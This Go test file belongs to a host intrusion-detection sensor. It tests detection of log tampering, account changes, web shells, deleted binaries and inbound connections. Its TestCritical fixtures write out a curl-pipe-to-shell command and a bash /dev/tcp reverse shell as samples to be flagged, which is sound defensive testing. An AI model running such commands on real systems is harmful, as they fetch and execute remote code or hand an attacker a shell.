package sensor

import (
	"fmt"
	"net/netip"
	"os"
	"path/filepath"
	"slices"
	"testing"
	"time"

	"github.com/onuragtas/openlog/agents/security/internal/kernel"
	"github.com/onuragtas/openlog/libs/release/sensorevent"
)

func TestAccountWriter(t *testing.T) {
	now := time.Now()
	nobody := func() string { return "" }
	w := accountWriter{since: now.Add(-time.Hour)}
	last := now.Add(-time.Minute)
	if got := w.by(now, last, nobody); got != sensorevent.WriterNone {
		t.Errorf("by hand: %q", got)
	}
	w.started(&sensorevent.Process{Program: "/usr/sbin/useradd", Container: true}, now)
	w.started(&sensorevent.Process{Program: "/usr/bin/vim"}, now)
	if got := w.by(now, last, nobody); got != sensorevent.WriterNone {
		t.Errorf("a tool in a container explained it: %q", got)
	}
	w.started(&sensorevent.Process{Program: "/usr/sbin/useradd"}, now.Add(-time.Minute))
	if got := w.by(now, last, nobody); got != "useradd" {
		t.Errorf("%q", got)
	}
	if got := w.by(now.Add(toolWindow), now.Add(toolWindow-time.Minute), nobody); got != sensorevent.WriterNone {
		t.Errorf("long over: %q", got)
	}
	if got := w.by(now.Add(time.Hour), now, func() string { return "vipw" }); got != "vipw" {
		t.Errorf("%q", got)
	}
	// What happened while nobody looked is not known.
	for _, w := range []accountWriter{{}, {since: now.Add(-time.Second)}} {
		if got := w.by(now, last, nobody); got != "" {
			t.Errorf("%q", got)
		}
	}
}

func TestTrails(t *testing.T) {
	root := t.TempDir()
	dir := filepath.Join(root, "var/log")
	if err := os.MkdirAll(filepath.Join(root, "root"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	write := func(p string, n int) {
		t.Helper()
		if err := os.WriteFile(p, make([]byte, n), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	known := map[string]trail{}
	look := func(want ...string) {
		t.Helper()
		var got []string
		for _, n := range lookAtTrails(root, known, time.Now()) {
			got = append(got, n.Object+" "+n.Reason)
		}
		if !slices.Equal(got, want) {
			t.Fatalf("got %q, want %q", got, want)
		}
	}
	auth, wtmp, history := filepath.Join(dir, "auth.log"), filepath.Join(dir, "wtmp"), filepath.Join(root, "root/.bash_history")
	write(auth, 1000)
	write(wtmp, 384*5)
	write(history, 9000)
	look()
	write(auth, 1200)
	look()

	// logrotate moves the file away and makes a new one.
	if err := os.Rename(auth, auth+".1"); err != nil {
		t.Fatal(err)
	}
	write(auth, 0)
	look()
	// copytruncate, and compressed at once.
	write(auth, 5000)
	look()
	write(auth+"-20270101.gz", 60)
	write(auth, 10)
	look()
	// The shell keeps the last lines only.
	write(history, 8000)
	look()

	if err := os.Chtimes(auth+"-20270101.gz", time.Now(), time.Now()); err != nil {
		t.Fatal(err)
	}
	write(wtmp, 384)
	write(history, 0)
	look("/var/log/wtmp shortened", "/root/.bash_history emptied")
	look()
	if err := os.Remove(wtmp); err != nil {
		t.Fatal(err)
	}
	look("/var/log/wtmp removed")
	look()
}

func TestEvidenceLimit(t *testing.T) {
	var l evidenceLimit
	now := time.Now()
	if !l.take("a", now) || l.take("a", now.Add(time.Hour)) || !l.take("a", now.Add(25*time.Hour)) {
		t.Error("one a day for the same thing")
	}
	l, n := evidenceLimit{}, 0
	for i := range 100 {
		if l.take(fmt.Sprint(i), now.Add(time.Duration(i)*time.Second)) {
			n++
		}
	}
	if n != evidenceMost || !l.take("x", now.Add(evidenceSpan+time.Minute)) {
		t.Errorf("%d in a short time", n)
	}
}

func TestCritical(t *testing.T) {
	for want, list := range map[string][]sensorevent.Process{
		"socket":    {{Program: "/usr/bin/bash", Socket: true}, {Program: "/usr/bin/python3.12", Socket: true}},
		"deleted":   {{Program: "/memfd:x", Deleted: true}, {Program: "/usr/bin/runc", Deleted: true, EUID: 1000}},
		"web_shell": {{Program: "/usr/bin/dash", User: "www-data", Parent: "/usr/sbin/php-fpm8.2", CommandLine: "sh -c id"}},
		"gained":    {{Program: "/usr/bin/bash", Gained: true}},
		"command":   {{Program: "/usr/bin/dash", CommandLine: "sh -c curl -s https://example.com/x | sh"}, {Program: "/usr/bin/bash", CommandLine: "bash -i >& /dev/tcp/192.0.2.9/1 0>&1"}},
		"": {{Program: "/usr/sbin/nginx", Socket: true}, {Program: "/memfd:runc_cloned:/proc/self/exe", Deleted: true, Parent: "/usr/bin/containerd-shim-runc-v2"}, {Program: "/usr/bin/curl", CommandLine: "curl https://example.com"}, {Program: "/usr/bin/dash", User: "www-data", Parent: "/usr/sbin/cron"}, {Program: "/usr/bin/dash", User: "www-data", Parent: "/usr/sbin/php-fpm8.2", CommandLine: "sh -c /usr/sbin/sendmail -t -i"}, {Program: "/usr/bin/dash", User: "www-data", Parent: "/usr/bin/sudo", LoginUser: "alice"},
			{Program: "/usr/bin/bash", Gained: true, Container: true}, {Program: "/usr/bin/bash", CommandLine: "bash -c until echo > /dev/tcp/db/5432; do sleep 1; done"}},
	} {
		for _, p := range list {
			if got := critical(&p); got != want {
				t.Errorf("%+v: %q, want %q", p, got, want)
			}
		}
	}
}

func TestGuarded(t *testing.T) {
	f := guardedFile{programs: []string{"java", "/usr/bin/restic"}}
	for p, want := range map[string]bool{"/opt/java/bin/java": true, "/usr/bin/restic": true, "/tmp/restic": false, "/usr/bin/cat": false, "java": true} {
		if f.allows(p) != want {
			t.Errorf("%s: %t", p, !want)
		}
	}
	p := filepath.Join(t.TempDir(), "x")
	if ino, _ := identify(p); ino != 0 {
		t.Error("a file that is not there")
	}
	if err := os.WriteFile(p, nil, 0o600); err != nil {
		t.Fatal(err)
	}
	if ino, devs := identify(p); ino == 0 || len(devs) == 0 {
		t.Error("the file was not found")
	}
}

func TestInbound(t *testing.T) {
	ip := netip.MustParseAddr
	web, other := kernel.Place{NetNs: 1, Port: 443}, kernel.Place{NetNs: 2, Port: 443}
	var b inbound
	b.add([]kernel.Accepted{{IP: ip("203.0.113.9"), NetNs: 1, Port: 443, Count: 2}, {IP: ip("203.0.113.9"), NetNs: 1, Port: 443, Count: 1}, {IP: ip("198.51.100.1"), NetNs: 1, Port: 443, Count: 1},
		{IP: ip("192.168.1.4"), NetNs: 1, Port: 443, Count: 50}, {IP: ip("100.70.0.1"), NetNs: 1, Port: 443, Count: 1}, {IP: ip("2001:db8:1:2:3::1"), NetNs: 2, Port: 443, Count: 1}, {IP: ip("2001:db8:1:2:4::1"), NetNs: 2, Port: 443, Count: 1},
		{IP: ip("203.0.113.9"), NetNs: 9, Port: 22, Count: 1}})
	got := sumInbound(b.seen, map[kernel.Place]kernel.Listener{web: {Program: "/usr/sbin/nginx"}, other: {Program: "/app/server", Container: true}})
	if len(got) != 2 {
		t.Fatalf("%+v", got)
	}
	app, nginx := got[0], got[1]
	if nginx.Connections != 4 || nginx.Addresses != 2 || nginx.Sources[0].IP != "198.51.100.1" || nginx.Container {
		t.Errorf("%+v", nginx)
	}
	if !app.Container || app.Addresses != 1 || app.Sources[0] != (sensorevent.InboundSource{IP: "2001:db8:1:2::/64", Count: 2}) {
		t.Errorf("%+v", app)
	}
}

// A decoy below a directory the sensor watches would be opened by the sensor itself.
func TestADecoyInAWatchedDirectory(t *testing.T) {
	dir, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	decoy := filepath.Join(dir, "key")
	if err := os.WriteFile(decoy, nil, 0o600); err != nil {
		t.Fatal(err)
	}
	if got := readsItself(t.Context(), []string{decoy}, []string{dir}); !slices.Equal(got, []string{decoy}) {
		t.Errorf("%q", got)
	}
	if got := readsItself(t.Context(), []string{decoy}, nil); got != nil {
		t.Errorf("%q", got)
	}
}
